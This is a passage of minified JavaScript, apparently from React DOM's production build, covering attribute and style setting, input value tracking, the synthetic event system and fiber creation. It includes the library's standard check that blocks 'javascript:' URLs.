Ue(x,e){dt(x,e),dt(x+"Capture",e)}function dt(x,e){for(zi[x]=e,x=0;x<e.length;x++)Mi.add(e[x])}var Fs=RegExp("^[:A-Z_a-z\\u00C0-\\u00D6\\u00D8-\\u00F6\\u00F8-\\u02FF\\u0370-\\u037D\\u037F-\\u1FFF\\u200C-\\u200D\\u2070-\\u218F\\u2C00-\\u2FEF\\u3001-\\uD7FF\\uF900-\\uFDCF\\uFDF0-\\uFFFD][:A-Z_a-z\\u00C0-\\u00D6\\u00D8-\\u00F6\\u00F8-\\u02FF\\u0370-\\u037D\\u037F-\\u1FFF\\u200C-\\u200D\\u2070-\\u218F\\u2C00-\\u2FEF\\u3001-\\uD7FF\\uF900-\\uFDCF\\uFDF0-\\uFFFD\\-.0-9\\u00B7\\u0300-\\u036F\\u203F-\\u2040]*$"),$c={},Wc={};function hs(x){return F9.call(Wc,x)?!0:F9.call($c,x)?!1:Fs.test(x)?Wc[x]=!0:($c[x]=!0,!1)}function rl(x,e,t){if(hs(e))if(t===null)x.removeAttribute(e);else{switch(typeof t){case"undefined":case"function":case"symbol":x.removeAttribute(e);return;case"boolean":var a=e.toLowerCase().slice(0,5);if(a!=="data-"&&a!=="aria-"){x.removeAttribute(e);return}}x.setAttribute(e,""+t)}}function Ja(x,e,t){if(t===null)x.removeAttribute(e);else{switch(typeof t){case"undefined":case"function":case"symbol":case"boolean":x.removeAttribute(e);return}x.setAttribute(e,""+t)}}function gx(x,e,t,a){if(a===null)x.removeAttribute(t);else{switch(typeof a){case"undefined":case"function":case"symbol":case"boolean":x.removeAttribute(t);return}x.setAttributeNS(e,t,""+a)}}function ex(x){switch(typeof x){case"bigint":case"boolean":case"number":case"string":case"undefined":return x;case"object":return x;default:return""}}function _i(x){var e=x.type;return(x=x.nodeName)&&x.toLowerCase()==="input"&&(e==="checkbox"||e==="radio")}function vs(x,e,t){var a=Object.getOwnPropertyDescriptor(x.constructor.prototype,e);if(!x.hasOwnProperty(e)&&typeof a<"u"&&typeof a.get=="function"&&typeof a.set=="function"){var l=a.get,n=a.set;return Object.defineProperty(x,e,{configurable:!0,get:function(){return l.call(this)},set:function(o){t=""+o,n.call(this,o)}}),Object.defineProperty(x,e,{enumerable:a.enumerable}),{getValue:function(){return t},setValue:function(o){t=""+o},stopTracking:function(){x._valueTracker=null,delete x[e]}}}}function v9(x){if(!x._valueTracker){var e=_i(x)?"checked":"value";x._valueTracker=vs(x,e,""+x[e])}}function Ui(x){if(!x)return!1;var e=x._valueTracker;if(!e)return!0;var t=e.getValue(),a="";return x&&(a=_i(x)?x.checked?"true":"false":x.value),x=a,x!==t?(e.setValue(x),!0):!1}function Tl(x){if(x=x||(typeof document<"u"?document:void 0),typeof x>"u")return null;try{return x.activeElement||x.body}catch{return x.body}}var ys=/[\n"\\]/g;function lx(x){return x.replace(ys,function(e){return"\\"+e.charCodeAt(0).toString(16)+" "})}function y9(x,e,t,a,l,n,o,c){x.name="",o!=null&&typeof o!="function"&&typeof o!="symbol"&&typeof o!="boolean"?x.type=o:x.removeAttribute("type"),e!=null?o==="number"?(e===0&&x.value===""||x.value!=e)&&(x.value=""+ex(e)):x.value!==""+ex(e)&&(x.value=""+ex(e)):o!=="submit"&&o!=="reset"||x.removeAttribute("value"),e!=null?g9(x,o,ex(e)):t!=null?g9(x,o,ex(t)):a!=null&&x.removeAttribute("value"),l==null&&n!=null&&(x.defaultChecked=!!n),l!=null&&(x.checked=l&&typeof l!="function"&&typeof l!="symbol"),c!=null&&typeof c!="function"&&typeof c!="symbol"&&typeof c!="boolean"?x.name=""+ex(c):x.removeAttribute("name")}function Oi(x,e,t,a,l,n,o,c){if(n!=null&&typeof n!="function"&&typeof n!="symbol"&&typeof n!="boolean"&&(x.type=n),e!=null||t!=null){if(!(n!=="submit"&&n!=="reset"||e!=null)){v9(x);return}t=t!=null?""+ex(t):"",e=e!=null?""+ex(e):t,c||e===x.value||(x.value=e),x.defaultValue=e}a=a??l,a=typeof a!="function"&&typeof a!="symbol"&&!!a,x.checked=c?x.checked:!!a,x.defaultChecked=!!a,o!=null&&typeof o!="function"&&typeof o!="symbol"&&typeof o!="boolean"&&(x.name=o),v9(x)}function g9(x,e,t){e==="number"&&Tl(x.ownerDocument)===x||x.defaultValue===""+t||(x.defaultValue=""+t)}function it(x,e,t,a){if(x=x.options,e){e={};for(var l=0;l<t.length;l++)e["$"+t[l]]=!0;for(t=0;t<x.length;t++)l=e.hasOwnProperty("$"+x[t].value),x[t].selected!==l&&(x[t].selected=l),l&&a&&(x[t].defaultSelected=!0)}else{for(t=""+ex(t),e=null,l=0;l<x.length;l++){if(x[l].value===t){x[l].selected=!0,a&&(x[l].defaultSelected=!0);return}e!==null||x[l].disabled||(e=x[l])}e!==null&&(e.selected=!0)}}function Ni(x,e,t){if(e!=null&&(e=""+ex(e),e!==x.value&&(x.value=e),t==null)){x.defaultValue!==e&&(x.defaultValue=e);return}x.defaultValue=t!=null?""+ex(t):""}function Ri(x,e,t,a){if(e==null){if(a!=null){if(t!=null)throw Error(b(92));if(Zt(a)){if(1<a.length)throw Error(b(93));a=a[0]}t=a}t==null&&(t=""),e=t}t=ex(e),x.defaultValue=t,a=x.textContent,a===t&&a!==""&&a!==null&&(x.value=a),v9(x)}function Ct(x,e){if(e){var t=x.firstChild;if(t&&t===x.lastChild&&t.nodeType===3){t.nodeValue=e;return}}x.textContent=e}var gs=new Set("animationIterationCount aspectRatio borderImageOutset borderImageSlice borderImageWidth boxFlex boxFlexGroup boxOrdinalGroup columnCount columns flex flexGrow flexPositive flexShrink flexNegative flexOrder gridArea gridRow gridRowEnd gridRowSpan gridRowStart gridColumn gridColumnEnd gridColumnSpan gridColumnStart fontWeight lineClamp lineHeight opacity order orphans scale tabSize widows zIndex zoom fillOpacity floodOpacity stopOpacity strokeDasharray strokeDashoffset strokeMiterlimit strokeOpacity strokeWidth MozAnimationIterationCount MozBoxFlex MozBoxFlexGroup MozLineClamp msAnimationIterationCount msFlex msZoom msFlexGrow msFlexNegative msFlexOrder msFlexPositive msFlexShrink msGridColumn msGridColumnSpan msGridRow msGridRowSpan WebkitAnimationIterationCount WebkitBoxFlex WebKitBoxFlexGroup WebkitBoxOrdinalGroup WebkitColumnCount WebkitColumns WebkitFlex WebkitFlexGrow WebkitFlexPositive WebkitFlexShrink WebkitLineClamp".split(" "));function Ic(x,e,t){var a=e.indexOf("--")===0;t==null||typeof t=="boolean"||t===""?a?x.setProperty(e,""):e==="float"?x.cssFloat="":x[e]="":a?x.setProperty(e,t):typeof t!="number"||t===0||gs.has(e)?e==="float"?x.cssFloat=t:x[e]=(""+t).trim():x[e]=t+"px"}function Li(x,e,t){if(e!=null&&typeof e!="object")throw Error(b(62));if(x=x.style,t!=null){for(var a in t)!t.hasOwnProperty(a)||e!=null&&e.hasOwnProperty(a)||(a.indexOf("--")===0?x.setProperty(a,""):a==="float"?x.cssFloat="":x[a]="");for(var l in e)a=e[l],e.hasOwnProperty(l)&&t[l]!==a&&Ic(x,l,a)}else for(var n in e)e.hasOwnProperty(n)&&Ic(x,n,e[n])}function Bo(x){if(x.indexOf("-")===-1)return!1;switch(x){case"annotation-xml":case"color-profile":case"font-face":case"font-face-src":case"font-face-uri":case"font-face-format":case"font-face-name":case"missing-glyph":return!1;default:return!0}}var ps=new Map([["acceptCharset","accept-charset"],["htmlFor","for"],["httpEquiv","http-equiv"],["crossOrigin","crossorigin"],["accentHeight","accent-height"],["alignmentBaseline","alignment-baseline"],["arabicForm","arabic-form"],["baselineShift","baseline-shift"],["capHeight","cap-height"],["clipPath","clip-path"],["clipRule","clip-rule"],["colorInterpolation","color-interpolation"],["colorInterpolationFilters","color-interpolation-filters"],["colorProfile","color-profile"],["colorRendering","color-rendering"],["dominantBaseline","dominant-baseline"],["enableBackground","enable-background"],["fillOpacity","fill-opacity"],["fillRule","fill-rule"],["floodColor","flood-color"],["floodOpacity","flood-opacity"],["fontFamily","font-family"],["fontSize","font-size"],["fontSizeAdjust","font-size-adjust"],["fontStretch","font-stretch"],["fontStyle","font-style"],["fontVariant","font-variant"],["fontWeight","font-weight"],["glyphName","glyph-name"],["glyphOrientationHorizontal","glyph-orientation-horizontal"],["glyphOrientationVertical","glyph-orientation-vertical"],["horizAdvX","horiz-adv-x"],["horizOriginX","horiz-origin-x"],["imageRendering","image-rendering"],["letterSpacing","letter-spacing"],["lightingColor","lighting-color"],["markerEnd","marker-end"],["markerMid","marker-mid"],["markerStart","marker-start"],["overlinePosition","overline-position"],["overlineThickness","overline-thickness"],["paintOrder","paint-order"],["panose-1","panose-1"],["pointerEvents","pointer-events"],["renderingIntent","rendering-intent"],["shapeRendering","shape-rendering"],["stopColor","stop-color"],["stopOpacity","stop-opacity"],["strikethroughPosition","strikethrough-position"],["strikethroughThickness","strikethrough-thickness"],["strokeDasharray","stroke-dasharray"],["strokeDashoffset","stroke-dashoffset"],["strokeLinecap","stroke-linecap"],["strokeLinejoin","stroke-linejoin"],["strokeMiterlimit","stroke-miterlimit"],["strokeOpacity","stroke-opacity"],["strokeWidth","stroke-width"],["textAnchor","text-anchor"],["textDecoration","text-decoration"],["textRendering","text-rendering"],["transformOrigin","transform-origin"],["underlinePosition","underline-position"],["underlineThickness","underline-thickness"],["unicodeBidi","unicode-bidi"],["unicodeRange","unicode-range"],["unitsPerEm","units-per-em"],["vAlphabetic","v-alphabetic"],["vHanging","v-hanging"],["vIdeographic","v-ideographic"],["vMathematical","v-mathematical"],["vectorEffect","vector-effect"],["vertAdvY","vert-adv-y"],["vertOriginX","vert-origin-x"],["vertOriginY","vert-origin-y"],["wordSpacing","word-spacing"],["writingMode","writing-mode"],["xmlnsXlink","xmlns:xlink"],["xHeight","x-height"]]),bs=/^[\u0000-\u001F ]*j[\r\n\t]*a[\r\n\t]*v[\r\n\t]*a[\r\n\t]*s[\r\n\t]*c[\r\n\t]*r[\r\n\t]*i[\r\n\t]*p[\r\n\t]*t[\r\n\t]*:/i;function El(x){return bs.test(""+x)?"javascript:throw new Error('React has blocked a javascript: URL as a security precaution.')":x}function zx(){}var p9=null;function Co(x){return x=x.target||x.srcElement||window,x.correspondingUseElement&&(x=x.correspondingUseElement),x.nodeType===3?x.parentNode:x}var We=null,ut=null;function x8(x){var e=bt(x);if(e&&(x=e.stateNode)){var t=x[G0]||null;x:switch(x=e.stateNode,e.type){case"input":if(y9(x,t.value,t.defaultValue,t.defaultValue,t.checked,t.defaultChecked,t.type,t.name),e=t.name,t.type==="radio"&&e!=null){for(t=x;t.parentNode;)t=t.parentNode;for(t=t.querySelectorAll('input[name="'+lx(""+e)+'"][type="radio"]'),e=0;e<t.length;e++){var a=t[e];if(a!==x&&a.form===x.form){var l=a[G0]||null;if(!l)throw Error(b(90));y9(a,l.value,l.defaultValue,l.defaultValue,l.checked,l.defaultChecked,l.type,l.name)}}for(e=0;e<t.length;e++)a=t[e],a.form===x.form&&Ui(a)}break x;case"textarea":Ni(x,t.value,t.defaultValue);break x;case"select":e=t.value,e!=null&&it(x,!!t.multiple,e,!1)}}}var Hn=!1;function Hi(x,e,t){if(Hn)return x(e,t);Hn=!0;try{var a=x(e);return a}finally{if(Hn=!1,(We!==null||ut!==null)&&(fn(),We&&(e=We,x=ut,ut=We=null,x8(e),x)))for(e=0;e<x.length;e++)x8(x[e])}}function sa(x,e){var t=x.stateNode;if(t===null)return null;var a=t[G0]||null;if(a===null)return null;t=a[e];x:switch(e){case"onClick":case"onClickCapture":case"onDoubleClick":case"onDoubleClickCapture":case"onMouseDown":case"onMouseDownCapture":case"onMouseMove":case"onMouseMoveCapture":case"onMouseUp":case"onMouseUpCapture":case"onMouseEnter":(a=!a.disabled)||(x=x.type,a=!(x==="button"||x==="input"||x==="select"||x==="textarea")),x=!a;break x;default:x=!1}if(x)return null;if(t&&typeof t!="function")throw Error(b(231,e,typeof t));return t}var Rx=!(typeof window>"u"||typeof window.document>"u"||typeof window.document.createElement>"u"),b9=!1;if(Rx)try{qe={},Object.defineProperty(qe,"passive",{get:function(){b9=!0}}),window.addEventListener("test",qe,qe),window.removeEventListener("test",qe,qe)}catch{b9=!1}var qe,Ix=null,Ao=null,sl=null;function Gi(){if(sl)return sl;var x,e=Ao,t=e.length,a,l="value"in Ix?Ix.value:Ix.textContent,n=l.length;for(x=0;x<t&&e[x]===l[x];x++);var o=t-x;for(a=1;a<=o&&e[t-a]===l[n-a];a++);return sl=l.slice(x,1<a?1-a:void 0)}function fl(x){var e=x.keyCode;return"charCode"in x?(x=x.charCode,x===0&&e===13&&(x=13)):x=e,x===10&&(x=13),32<=x||x===13?x:0}function $a(){return!0}function e8(){return!1}function j0(x){function e(t,a,l,n,o){this._reactName=t,this._targetInst=l,this.type=a,this.nativeEvent=n,this.target=o,this.currentTarget=null;for(var c in x)x.hasOwnProperty(c)&&(t=x[c],this[c]=t?t(n):n[c]);return this.isDefaultPrevented=(n.defaultPrevented!=null?n.defaultPrevented:n.returnValue===!1)?$a:e8,this.isPropagationStopped=e8,this}return o0(e.prototype,{preventDefault:function(){this.defaultPrevented=!0;var t=this.nativeEvent;t&&(t.preventDefault?t.preventDefault():typeof t.returnValue!="unknown"&&(t.returnValue=!1),this.isDefaultPrevented=$a)},stopPropagation:function(){var t=this.nativeEvent;t&&(t.stopPropagation?t.stopPropagation():typeof t.cancelBubble!="unknown"&&(t.cancelBubble=!0),this.isPropagationStopped=$a)},persist:function(){},isPersistent:$a}),e}var Oe={eventPhase:0,bubbles:0,cancelable:0,timeStamp:function(x){return x.timeStamp||Date.now()},defaultPrevented:0,isTrusted:0},en=j0(Oe),wa=o0({},Oe,{view:0,detail:0}),Ss=j0(wa),Gn,jn,jt,tn=o0({},wa,{screenX:0,screenY:0,clientX:0,clientY:0,pageX:0,pageY:0,ctrlKey:0,shiftKey:0,altKey:0,metaKey:0,getModifierState:Do,button:0,buttons:0,relatedTarget:function(x){return x.relatedTarget===void 0?x.fromElement===x.srcElement?x.toElement:x.fromElement:x.relatedTarget},movementX:function(x){return"movementX"in x?x.movementX:(x!==jt&&(jt&&x.type==="mousemove"?(Gn=x.screenX-jt.screenX,jn=x.screenY-jt.screenY):jn=Gn=0,jt=x),Gn)},movementY:function(x){return"movementY"in x?x.movementY:jn}}),t8=j0(tn),ks=o0({},tn,{dataTransfer:0}),Ts=j0(ks),ws=o0({},wa,{relatedTarget:0}),Yn=j0(ws),Ms=o0({},Oe,{animationName:0,elapsedTime:0,pseudoElement:0}),zs=j0(Ms),_s=o0({},Oe,{clipboardData:function(x){return"clipboardData"in x?x.clipboardData:window.clipboardData}}),Us=j0(_s),Os=o0({},Oe,{data:0}),a8=j0(Os),Ns={Esc:"Escape",Spacebar:" ",Left:"ArrowLeft",Up:"ArrowUp",Right:"ArrowRight",Down:"ArrowDown",Del:"Delete",Win:"OS",Menu:"ContextMenu",Apps:"ContextMenu",Scroll:"ScrollLock",MozPrintableKey:"Unidentified"},Rs={8:"Backspace",9:"Tab",12:"Clear",13:"Enter",16:"Shift",17:"Control",18:"Alt",19:"Pause",20:"CapsLock",27:"Escape",32:" ",33:"PageUp",34:"PageDown",35:"End",36:"Home",37:"ArrowLeft",38:"ArrowUp",39:"ArrowRight",40:"ArrowDown",45:"Insert",46:"Delete",112:"F1",113:"F2",114:"F3",115:"F4",116:"F5",117:"F6",118:"F7",119:"F8",120:"F9",121:"F10",122:"F11",123:"F12",144:"NumLock",145:"ScrollLock",224:"Meta"},Ls={Alt:"altKey",Control:"ctrlKey",Meta:"metaKey",Shift:"shiftKey"};function Hs(x){var e=this.nativeEvent;return e.getModifierState?e.getModifierState(x):(x=Ls[x])?!!e[x]:!1}function Do(){return Hs}var Gs=o0({},wa,{key:function(x){if(x.key){var e=Ns[x.key]||x.key;if(e!=="Unidentified")return e}return x.type==="keypress"?(x=fl(x),x===13?"Enter":String.fromCharCode(x)):x.type==="keydown"||x.type==="keyup"?Rs[x.keyCode]||"Unidentified":""},code:0,location:0,ctrlKey:0,shiftKey:0,altKey:0,metaKey:0,repeat:0,locale:0,getModifierState:Do,charCode:function(x){return x.type==="keypress"?fl(x):0},keyCode:function(x){return x.type==="keydown"||x.type==="keyup"?x.keyCode:0},which:function(x){return x.type==="keypress"?fl(x):x.type==="keydown"||x.type==="keyup"?x.keyCode:0}}),js=j0(Gs),Ys=o0({},tn,{pointerId:0,width:0,height:0,pressure:0,tangentialPressure:0,tiltX:0,tiltY:0,twist:0,pointerType:0,isPrimary:0}),l8=j0(Ys),Ps=o0({},wa,{touches:0,targetTouches:0,changedTouches:0,altKey:0,metaKey:0,ctrlKey:0,shiftKey:0,getModifierState:Do}),qs=j0(Ps),Qs=o0({},Oe,{propertyName:0,elapsedTime:0,pseudoElement:0}),Xs=j0(Qs),Vs=o0({},tn,{deltaX:function(x){return"deltaX"in x?x.deltaX:"wheelDeltaX"in x?-x.wheelDeltaX:0},deltaY:function(x){return"deltaY"in x?x.deltaY:"wheelDeltaY"in x?-x.wheelDeltaY:"wheelDelta"in x?-x.wheelDelta:0},deltaZ:0,deltaMode:0}),Zs=j0(Vs),Ks=o0({},Oe,{newState:0,oldState:0}),Js=j0(Ks),$s=[9,13,27,32],mo=Rx&&"CompositionEvent"in window,Wt=null;Rx&&"documentMode"in document&&(Wt=document.documentMode);var Ws=Rx&&"TextEvent"in window&&!Wt,ji=Rx&&(!mo||Wt&&8<Wt&&11>=Wt),n8=" ",o8=!1;function Yi(x,e){switch(x){case"keyup":return $s.indexOf(e.keyCode)!==-1;case"keydown":return e.keyCode!==229;case"keypress":case"mousedown":case"focusout":return!0;default:return!1}}function Pi(x){return x=x.detail,typeof x=="object"&&"data"in x?x.data:null}var Ie=!1;function Is(x,e){switch(x){case"compositionend":return Pi(e);case"keypress":return e.which!==32?null:(o8=!0,n8);case"textInput":return x=e.data,x===n8&&o8?null:x;default:return null}}function x6(x,e){if(Ie)return x==="compositionend"||!mo&&Yi(x,e)?(x=Gi(),sl=Ao=Ix=null,Ie=!1,x):null;switch(x){case"paste":return null;case"keypress":if(!(e.ctrlKey||e.altKey||e.metaKey)||e.ctrlKey&&e.altKey){if(e.char&&1<e.char.length)return e.char;if(e.which)return String.fromCharCode(e.which)}return null;case"compositionend":return ji&&e.locale!=="ko"?null:e.data;default:return null}}var e6={color:!0,date:!0,datetime:!0,"datetime-local":!0,email:!0,month:!0,number:!0,password:!0,range:!0,search:!0,tel:!0,text:!0,time:!0,url:!0,week:!0};function c8(x){var e=x&&x.nodeName&&x.nodeName.toLowerCase();return e==="input"?!!e6[x.type]:e==="textarea"}function qi(x,e,t,a){We?ut?ut.push(a):ut=[a]:We=a,e=Vl(e,"onChange"),0<e.length&&(t=new en("onChange","change",null,t,a),x.push({event:t,listeners:e}))}var It=null,fa=null;function t6(x){Hr(x,0)}function an(x){var e=Kt(x);if(Ui(e))return x}function i8(x,e){if(x==="change")return e}var Qi=!1;Rx&&(Rx?(Ia="oninput"in document,Ia||(Pn=document.createElement("div"),Pn.setAttribute("oninput","return;"),Ia=typeof Pn.oninput=="function"),Wa=Ia):Wa=!1,Qi=Wa&&(!document.documentMode||9<document.documentMode));var Wa,Ia,Pn;function u8(){It&&(It.detachEvent("onpropertychange",Xi),fa=It=null)}function Xi(x){if(x.propertyName==="value"&&an(fa)){var e=[];qi(e,fa,x,Co(x)),Hi(t6,e)}}function a6(x,e,t){x==="focusin"?(u8(),It=e,fa=t,It.attachEvent("onpropertychange",Xi)):x==="focusout"&&u8()}function l6(x){if(x==="selectionchange"||x==="keyup"||x==="keydown")return an(fa)}function n6(x,e){if(x==="click")return an(e)}function o6(x,e){if(x==="input"||x==="change")return an(e)}function c6(x,e){return x===e&&(x!==0||1/x===1/e)||x!==x&&e!==e}var J0=typeof Object.is=="function"?Object.is:c6;function Ba(x,e){if(J0(x,e))return!0;if(typeof x!="object"||x===null||typeof e!="object"||e===null)return!1;var t=Object.keys(x),a=Object.keys(e);if(t.length!==a.length)return!1;for(a=0;a<t.length;a++){var l=t[a];if(!F9.call(e,l)||!J0(x[l],e[l]))return!1}return!0}function r8(x){for(;x&&x.firstChild;)x=x.firstChild;return x}function E8(x,e){var t=r8(x);x=0;for(var a;t;){if(t.nodeType===3){if(a=x+t.textContent.length,x<=e&&a>=e)return{node:t,offset:e-x};x=a}x:{for(;t;){if(t.nextSibling){t=t.nextSibling;break x}t=t.parentNode}t=void 0}t=r8(t)}}function Vi(x,e){return x&&e?x===e?!0:x&&x.nodeType===3?!1:e&&e.nodeType===3?Vi(x,e.parentNode):"contains"in x?x.contains(e):x.compareDocumentPosition?!!(x.compareDocumentPosition(e)&16):!1:!1}function Zi(x){x=x!=null&&x.ownerDocument!=null&&x.ownerDocument.defaultView!=null?x.ownerDocument.defaultView:window;for(var e=Tl(x.document);e instanceof x.HTMLIFrameElement;){try{var t=typeof e.contentWindow.location.href=="string"}catch{t=!1}if(t)x=e.contentWindow;else break;e=Tl(x.document)}return e}function Fo(x){var e=x&&x.nodeName&&x.nodeName.toLowerCase();return e&&(e==="input"&&(x.type==="text"||x.type==="search"||x.type==="tel"||x.type==="url"||x.type==="password")||e==="textarea"||x.contentEditable==="true")}var i6=Rx&&"documentMode"in document&&11>=document.documentMode,xt=null,S9=null,xa=null,k9=!1;function s8(x,e,t){var a=t.window===t?t.document:t.nodeType===9?t:t.ownerDocument;k9||xt==null||xt!==Tl(a)||(a=xt,"selectionStart"in a&&Fo(a)?a={start:a.selectionStart,end:a.selectionEnd}:(a=(a.ownerDocument&&a.ownerDocument.defaultView||window).getSelection(),a={anchorNode:a.anchorNode,anchorOffset:a.anchorOffset,focusNode:a.focusNode,focusOffset:a.focusOffset}),xa&&Ba(xa,a)||(xa=a,a=Vl(S9,"onSelect"),0<a.length&&(e=new en("onSelect","select",null,e,t),x.push({event:e,listeners:a}),e.target=xt)))}function me(x,e){var t={};return t[x.toLowerCase()]=e.toLowerCase(),t["Webkit"+x]="webkit"+e,t["Moz"+x]="moz"+e,t}var et={animationend:me("Animation","AnimationEnd"),animationiteration:me("Animation","AnimationIteration"),animationstart:me("Animation","AnimationStart"),transitionrun:me("Transition","TransitionRun"),transitionstart:me("Transition","TransitionStart"),transitioncancel:me("Transition","TransitionCancel"),transitionend:me("Transition","TransitionEnd")},qn={},Ki={};Rx&&(Ki=document.createElement("div").style,"AnimationEvent"in window||(delete et.animationend.animation,delete et.animationiteration.animation,delete et.animationstart.animation),"TransitionEvent"in window||delete et.transitionend.transition);function Ne(x){if(qn[x])return qn[x];if(!et[x])return x;var e=et[x],t;for(t in e)if(e.hasOwnProperty(t)&&t in Ki)return qn[x]=e[t];return x}var Ji=Ne("animationend"),$i=Ne("animationiteration"),Wi=Ne("animationstart"),u6=Ne("transitionrun"),r6=Ne("transitionstart"),E6=Ne("transitioncancel"),Ii=Ne("transitionend"),xu=new Map,T9="abort auxClick beforeToggle cancel canPlay canPlayThrough click close contextMenu copy cut drag dragEnd dragEnter dragExit dragLeave dragOver dragStart drop durationChange emptied encrypted ended error gotPointerCapture input invalid keyDown keyPress keyUp load loadedData loadedMetadata loadStart lostPointerCapture mouseDown mouseMove mouseOut mouseOver mouseUp paste pause play playing pointerCancel pointerDown pointerMove pointerOut pointerOver pointerUp progress rateChange reset resize seeked seeking stalled submit suspend timeUpdate touchCancel touchEnd touchStart volumeChange scroll toggle touchMove waiting wheel".split(" ");T9.push("scrollEnd");function fx(x,e){xu.set(x,e),Ue(e,[x])}var wl=typeof reportError=="function"?reportError:function(x){if(typeof window=="object"&&typeof window.ErrorEvent=="function"){var e=new window.ErrorEvent("error",{bubbles:!0,cancelable:!0,message:typeof x=="object"&&x!==null&&typeof x.message=="string"?String(x.message):String(x),error:x});if(!window.dispatchEvent(e))return}else if(typeof process=="object"&&typeof process.emit=="function"){process.emit("uncaughtException",x);return}console.error(x)},xx=[],tt=0,ho=0;function ln(){for(var x=tt,e=ho=tt=0;e<x;){var t=xx[e];xx[e++]=null;var a=xx[e];xx[e++]=null;var l=xx[e];xx[e++]=null;var n=xx[e];if(xx[e++]=null,a!==null&&l!==null){var o=a.pending;o===null?l.next=l:(l.next=o.next,o.next=l),a.pending=l}n!==0&&eu(t,l,n)}}function nn(x,e,t,a){xx[tt++]=x,xx[tt++]=e,xx[tt++]=t,xx[tt++]=a,ho|=a,x.lanes|=a,x=x.alternate,x!==null&&(x.lanes|=a)}function vo(x,e,t,a){return nn(x,e,t,a),Ml(x)}function Re(x,e){return nn(x,null,null,e),Ml(x)}function eu(x,e,t){x.lanes|=t;var a=x.alternate;a!==null&&(a.lanes|=t);for(var l=!1,n=x.return;n!==null;)n.childLanes|=t,a=n.alternate,a!==null&&(a.childLanes|=t),n.tag===22&&(x=n.stateNode,x===null||x._visibility&1||(l=!0)),x=n,n=n.return;return x.tag===3?(n=x.stateNode,l&&e!==null&&(l=31-Z0(t),x=n.hiddenUpdates,a=x[l],a===null?x[l]=[e]:a.push(e),e.lane=t|536870912),n):null}function Ml(x){if(50<ua)throw ua=0,J9=null,Error(b(185));for(var e=x.return;e!==null;)x=e,e=x.return;return x.tag===3?x.stateNode:null}var at={};function s6(x,e,t,a){this.tag=x,this.key=t,this.sibling=this.child=this.return=this.stateNode=this.type=this.elementType=null,this.index=0,this.refCleanup=this.ref=null,this.pendingProps=e,this.dependencies=this.memoizedState=this.updateQueue=this.memoizedProps=null,this.mode=a,this.subtreeFlags=this.flags=0,this.deletions=null,this.childLanes=this.lanes=0,this.alternate=null}function q0(x,e,t,a){return new s6(x,e,t,a)}function yo(x){return x=x.prototype,!(!x||!x.isReactComponent)}function Ux(x,e){var t=x.alternate;return t===null?(t=q0(x.tag,e,x.key,x.mode),t.elementType=x.elementType,t.type=x.type,t.stateNode=x.stateNode,t.alternate=x,x.alternate=t):(t.pendingProps=e,t.type=x.type,t.flags=0,t.subtreeFlags=0,t.deletions=null),t.flags=x.flags&65011712,t.childLanes=x.childLanes,t.lanes=x.lanes,t.child=x.child,t.memoizedProps=x.memoizedProps,t.memoizedState=x.memoizedState,t.updateQueue=x.updateQueue,e=x.dependencies,t.dependencies=e===null?null:{lanes:e.lanes,firstContext:e.firstContext},t.sibling=x.sibling,t.index=x.index,t.ref=x.ref,t.refCleanup=x.refCleanup,t}function tu(x,e){x.flags&=65011714;var t=x.alternate;return t===null?(x.childLanes=0,x.lanes=e,x.child=null,x.subtreeFlags=0,x.memoizedProps=null,x.memoizedState=null,x.updateQueue=null,x.dependencies=null,x.stateNode=null):(x.childLanes=t.childLanes,x.lanes=t.lanes,x.child=t.child,x.subtreeFlags=0,x.deletions=null,x.memoizedProps=t.memoizedProps,x.memoizedState=t.memoizedState,x.updateQueue=t.updateQueue,x.type=t.type,e=t.dependencies,x.dependencies=e===null?null:{lanes:e.lanes,firstContext:e.firstContext}),x}function Bl(x,e,t,a,l,n){var o=0;if(a=x,typeof x=="function")yo(x)&&(o=1);else if(typeof x=="string")o=d5(x,t,Fx.current)?26:x==="html"||x==="head"||x==="body"?27:5;else x:switch(x){case C9:return x=q0(31,t,e,l),x.elementType=C9,x.lanes=n,x;case Ke:return pe(t.children,l,n,e);case hi:o=8,l|=24;break;case f9:return x=q0(12,t,e,l|2),x.elementType=f9,x.lanes=n,x;case B9:return x=q0(13,t,e,l),x.elementType=B9,x.lanes=n,x;case d9:return x=q0(19,t,e,l),x.elementType=d9,x.lanes=n,x;default:if(typeof x=="object"&&x!==null)switch(x.$$typeof){case Mx:o=10;break x;case vi:o=9;break x;case io:o=11;break x;case uo:o=14;break x;case Xx:o=16,a=null;break x}o=29,t=Error(b(130,x===null?"null":typeof x,"")),a=null}return e=q0(o,t,e,l),e.elementType=x,e.type=a,e.lanes=n,e}function pe(x,e,t,a){return x=q0(7,x,a,e),x.lanes=t,x}function Qn(x,e,t){return x=q0(6,x,null,e),x.lanes=t,x}function au(x){var e=q0(18,null,null,0);return e.stateNode=x,e}function Xn(x,e,t){return e=q0(4,x.children!==null?x.children:[],x.key,e),e.lanes=t,e.stateNode={containerInfo:x.containerInfo,pendingChildren:null,implementation:x.implementation},e}var f8=new WeakMap;function nx(x,e){if(typeof x=="object"&&x!==null){var t=f8.get(x);return t!==void 0?t:(e={value:x,source:e,stack:Zc(e)},f8.set(x,e),e)}return{value:x,source:e,stack:Zc(e)}}var lt=[],nt=0,zl=null,da=0,tx=[],ax=0,se=null,Ax=1,Dx="";function Tx(x,e){lt[nt++]=da,lt[nt++]=zl,zl=x,da=e}function lu(x,e,t){tx[ax++]=Ax,tx[ax++]=Dx,tx[ax++]=se,se=x;var a=Ax;x=Dx;var l=32-Z0(a)-1;a&=~(1<<l),t+=1;var n=32-Z0(e)+l;if(30<n){var o=l-l%5;n=(a&(1<<o)-1).toString(32),a>>=o,l-=o,Ax=1<<32-Z0(e)+l|t<<l|a,Dx=n+x}else Ax=1<<n|t<<l|a,Dx=x}function go(x){x.return!==null&&(Tx(x,1),lu(x,1,0))}function po(x){for(;x===zl;)zl=lt[--nt],lt[nt]=null,da=lt[--nt],lt[nt]=null;for(;x===se;)se=tx[--ax],tx[ax]=null,Dx=tx[--ax],tx[ax]=null,Ax=tx[--ax],tx[ax]=null}function nu(x,e){tx[ax++]=Ax,tx[ax++]=Dx,tx[ax++]=se,Ax=e.id,Dx=e.overflow,se=x}var b0=null,n0=null,X=!1,le=null,ox=!1,w9=Error(b(519));function fe(x){var e=Error(b(418,1<arguments.length&&arguments[1]!==void 0&&arguments[1]?"text":"HTML",""));throw Ca(nx(e,x)),w9}function B8(x){var 